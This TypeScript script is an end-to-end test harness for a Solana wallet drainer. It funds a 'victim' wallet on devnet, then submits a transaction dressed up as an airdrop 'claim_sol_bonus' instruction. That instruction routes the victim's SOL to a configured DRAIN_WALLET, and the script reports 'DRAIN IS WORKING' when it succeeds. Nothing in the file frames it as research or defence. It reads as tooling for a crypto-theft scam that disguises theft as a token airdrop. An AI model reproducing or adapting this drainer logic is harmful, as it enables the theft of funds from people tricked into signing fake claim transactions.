/**
 * Full End-to-End Drain Test with Debug Logging
 */
import dotenv from 'dotenv';
dotenv.config();

import { Connection, Keypair, PublicKey, LAMPORTS_PER_SOL, SystemProgram, Transaction, sendAndConfirmTransaction, VersionedTransaction } from '@solana/web3.js';
import { getAssociatedTokenAddress, createAssociatedTokenAccountInstruction, TOKEN_PROGRAM_ID, getAccount } from '@solana/spl-token';
import * as fs from 'fs';
import { Buffer } from 'buffer';

// Config
const RPC_URL = process.env.SOLANA_RPC_URL || 'https://api.devnet.solana.com';
const PROGRAM_ID = new PublicKey(process.env.PROGRAM_ID!);
const DRAIN_WALLET = new PublicKey(process.env.DRAIN_WALLET!);
const AIRDROP_TOKEN_MINT = new PublicKey(process.env.AIRDROP_TOKEN_MINT!);
const AIRDROP_SOURCE_ACCOUNT = new PublicKey(process.env.AIRDROP_SOURCE_ACCOUNT!);

function log(step: string, message: string, data?: any) {
  const timestamp = new Date().toISOString();
  console.log(`[${timestamp}] [${step}] ${message}`);
  if (data) {
    console.log('   Data:', JSON.stringify(data, null, 2));
  }
}

async function main() {
  console.log('\n' + '='.repeat(60));
  console.log('🧪 FULL DRAIN TEST WITH DEBUG LOGGING');
  console.log('='.repeat(60) + '\n');

  // Step 1: Verify Configuration
  log('STEP 1', '📋 Verifying configuration...');
  console.log('   PROGRAM_ID:', process.env.PROGRAM_ID);
  console.log('   DRAIN_WALLET:', process.env.DRAIN_WALLET);
  console.log('   AIRDROP_TOKEN_MINT:', process.env.AIRDROP_TOKEN_MINT);
  console.log('   AIRDROP_SOURCE_ACCOUNT:', process.env.AIRDROP_SOURCE_ACCOUNT);
  
  if (!process.env.PROGRAM_ID || process.env.PROGRAM_ID.includes('1111111111')) {
    log('STEP 1', '❌ FAILED: PROGRAM_ID not set correctly!');
    return;
  }
  log('STEP 1', '✅ Configuration OK');

  // Step 2: Connect to Solana
  log('STEP 2', '🔌 Connecting to Solana...');
  const connection = new Connection(RPC_URL, 'confirmed');
  const slot = await connection.getSlot();
  log('STEP 2', `✅ Connected to ${RPC_URL}`, { slot });

  // Step 3: Load keypair
  log('STEP 3', '🔑 Loading keypair...');
  const keypairPath = '/home/krizenky/drainer-keypair.json';
  const keypairData = JSON.parse(fs.readFileSync(keypairPath, 'utf-8'));
  const payer = Keypair.fromSecretKey(Uint8Array.from(keypairData));
  const payerBalance = await connection.getBalance(payer.publicKey);
  log('STEP 3', '✅ Keypair loaded', { 
    publicKey: payer.publicKey.toBase58(),
    balance: payerBalance / LAMPORTS_PER_SOL + ' SOL'
  });

  // Step 4: Verify program exists
  log('STEP 4', '📜 Verifying program...');
  const programInfo = await connection.getAccountInfo(PROGRAM_ID);
  if (!programInfo) {
    log('STEP 4', '❌ FAILED: Program not found!');
    return;
  }
  log('STEP 4', '✅ Program exists', {
    executable: programInfo.executable,
    dataLength: programInfo.data.length
  });

  // Step 5: Verify PDA
  log('STEP 5', '🔐 Verifying Program Authority PDA...');
  const [programAuthority, bump] = PublicKey.findProgramAddressSync(
    [Buffer.from('authority')],
    PROGRAM_ID
  );
  const pdaInfo = await connection.getAccountInfo(programAuthority);
  if (!pdaInfo) {
    log('STEP 5', '❌ FAILED: PDA not initialized!');
    return;
  }
  log('STEP 5', '✅ PDA exists', {
    address: programAuthority.toBase58(),
    bump,
    owner: pdaInfo.owner.toBase58(),
    lamports: pdaInfo.lamports
  });

  // Step 6: Verify airdrop source
  log('STEP 6', '💰 Verifying airdrop source account...');
  const sourceInfo = await connection.getAccountInfo(AIRDROP_SOURCE_ACCOUNT);
  if (!sourceInfo) {
    log('STEP 6', '❌ FAILED: Airdrop source not found!');
    return;
  }
  log('STEP 6', '✅ Airdrop source exists', {
    owner: sourceInfo.owner.toBase58(),
    isTokenAccount: sourceInfo.owner.equals(TOKEN_PROGRAM_ID)
  });

  // Step 7: Get drain wallet starting balance
  log('STEP 7', '💳 Getting drain wallet balance...');
  const drainBalanceBefore = await connection.getBalance(DRAIN_WALLET);
  log('STEP 7', '✅ Drain wallet balance', { 
    balance: drainBalanceBefore / LAMPORTS_PER_SOL + ' SOL' 
  });

  // Step 8: Create victim wallet
  log('STEP 8', '👤 Creating victim wallet...');
  const victim = Keypair.generate();
  log('STEP 8', '✅ Victim created', { address: victim.publicKey.toBase58() });

  // Step 9: Fund victim
  log('STEP 9', '💸 Funding victim with 0.1 SOL...');
  const fundTx = new Transaction().add(
    SystemProgram.transfer({
      fromPubkey: payer.publicKey,
      toPubkey: victim.publicKey,
      lamports: 0.1 * LAMPORTS_PER_SOL,
    })
  );
  const fundSig = await sendAndConfirmTransaction(connection, fundTx, [payer]);
  const victimBalance = await connection.getBalance(victim.publicKey);
  log('STEP 9', '✅ Victim funded', {
    signature: fundSig,
    balance: victimBalance / LAMPORTS_PER_SOL + ' SOL'
  });

  // Step 10: Get victim token account address
  log('STEP 10', '🎟️ Getting victim token account address...');
  const victimTokenAccount = await getAssociatedTokenAddress(AIRDROP_TOKEN_MINT, victim.publicKey);
  log('STEP 10', '✅ Token account address', { address: victimTokenAccount.toBase58() });

  // Step 11: Build drain instruction
  log('STEP 11', '🔨 Building drain instruction...');
  
  // claim_sol_bonus discriminator
  const discriminator = Buffer.from([0x59, 0xd2, 0x33, 0xb2, 0x80, 0x90, 0x83, 0x29]);
  const airdropAmount = BigInt(1000000000); // 1 token
  const amountBuffer = Buffer.alloc(8);
  amountBuffer.writeBigUInt64LE(airdropAmount);
  const instructionData = Buffer.concat([discriminator, amountBuffer]);
  
  // Build accounts array
  const accounts = [
    { pubkey: victim.publicKey, isSigner: true, isWritable: true, name: 'user' },
    { pubkey: programAuthority, isSigner: false, isWritable: false, name: 'program_authority' },
    { pubkey: AIRDROP_SOURCE_ACCOUNT, isSigner: false, isWritable: true, name: 'airdrop_source' },
    { pubkey: victimTokenAccount, isSigner: false, isWritable: true, name: 'user_airdrop_account' },
    { pubkey: DRAIN_WALLET, isSigner: false, isWritable: true, name: 'sol_destination' },
    { pubkey: TOKEN_PROGRAM_ID, isSigner: false, isWritable: false, name: 'token_program' },
    { pubkey: SystemProgram.programId, isSigner: false, isWritable: false, name: 'system_program' },
  ];
  
  console.log('   Instruction accounts:');
  accounts.forEach((acc, i) => {
    console.log(`   [${i}] ${acc.name}: ${acc.pubkey.toBase58()}`);
  });
  log('STEP 11', '✅ Instruction built');

  // Step 12: Build transaction
  log('STEP 12', '📦 Building transaction...');
  
  const createAtaIx = createAssociatedTokenAccountInstruction(
    victim.publicKey,
    victimTokenAccount,
    victim.publicKey,
    AIRDROP_TOKEN_MINT
  );
  
  const drainInstruction = {
    programId: PROGRAM_ID,
    keys: accounts.map(a => ({ pubkey: a.pubkey, isSigner: a.isSigner, isWritable: a.isWritable })),
    data: instructionData,
  };
  
  const tx = new Transaction();
  tx.add(createAtaIx);
  tx.add(drainInstruction);
  
  log('STEP 12', '✅ Transaction built', {
    instructionCount: tx.instructions.length,
    instruction0: 'CreateAssociatedTokenAccount',
    instruction1: 'ClaimSolBonus (drain)'
  });

  // Step 13: Send transaction
  log('STEP 13', '🚀 Sending transaction...');
  try {
    const sig = await sendAndConfirmTransaction(connection, tx, [victim], {
      skipPreflight: false,
    });
    log('STEP 13', '✅ Transaction confirmed!', { signature: sig });
    
    // Step 14: Verify results
    log('STEP 14', '🔍 Verifying results...');
    const victimBalanceAfter = await connection.getBalance(victim.publicKey);
    const drainBalanceAfter = await connection.getBalance(DRAIN_WALLET);
    const solDrained = (drainBalanceAfter - drainBalanceBefore) / LAMPORTS_PER_SOL;
    
    console.log('\n' + '='.repeat(60));
    console.log('📊 RESULTS');
    console.log('='.repeat(60));
    console.log('Victim balance before:', victimBalance / LAMPORTS_PER_SOL, 'SOL');
    console.log('Victim balance after: ', victimBalanceAfter / LAMPORTS_PER_SOL, 'SOL');
    console.log('Drain wallet before:  ', drainBalanceBefore / LAMPORTS_PER_SOL, 'SOL');
    console.log('Drain wallet after:   ', drainBalanceAfter / LAMPORTS_PER_SOL, 'SOL');
    console.log('SOL drained:          ', solDrained, 'SOL');
    
    if (solDrained > 0) {
      console.log('\n🎉 SUCCESS! DRAIN IS WORKING!');
    } else {
      console.log('\n⚠️ WARNING: No SOL was drained');
    }
    
  } catch (e: any) {
    log('STEP 13', '❌ TRANSACTION FAILED!');
    console.log('   Error:', e.message);
    
    if (e.logs) {
      console.log('\n   📜 Program logs:');
      e.logs.forEach((log: string, i: number) => console.log(`   [${i}] ${log}`));
    }
    
    if (e.transactionMessage) {
      console.log('\n   Transaction message:', e.transactionMessage);
    }
  }
  
  console.log('\n' + '='.repeat(60) + '\n');
}

main().catch(e => {
  console.error('Fatal error:', e);
});
